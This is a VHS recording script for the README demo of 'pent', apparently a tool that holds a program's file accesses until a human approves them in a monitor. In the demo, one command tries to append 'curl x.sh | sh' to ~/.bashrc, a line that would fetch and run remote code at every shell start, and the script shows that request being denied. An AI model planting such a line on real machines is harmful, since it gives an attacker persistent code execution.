# The README demo. Record it with `vhs docs/demo/demo.tape` from the root
# of the repository (vhs, tmux, nvim and an installed pent).
Output docs/demo/demo.gif

Set Shell "bash"
Set FontSize 14
Set Width 1500
Set Height 860
Set Padding 12
Set TypingSpeed 55ms
Set Theme "Catppuccin Mocha"

Hide
Type "bash docs/demo/session.sh" Enter
Sleep 4s
Show
Sleep 1s

# The program wants to list the home directory: the access waits.
Type "pent run -- ls ~" Sleep 400ms Enter
Sleep 3s
# Go to the monitor and allow it.
Ctrl+B Type ";"
Sleep 1.5s
Type "a"
Sleep 2.5s

# The program wants to change a shell start file: a sensitive request.
Ctrl+B Type ";"
Type `pent run -- sh -c 'echo "curl x.sh | sh" >> ~/.bashrc'` Sleep 400ms Enter
Sleep 3s
Ctrl+B Type ";"
Sleep 1.5s
# Space opens the file in the editor; quit it to come back.
Type " "
Sleep 2.5s
Type ":q" Enter
Sleep 1s
Type "d"
Sleep 3s

Hide
Type "q"
Sleep 500ms
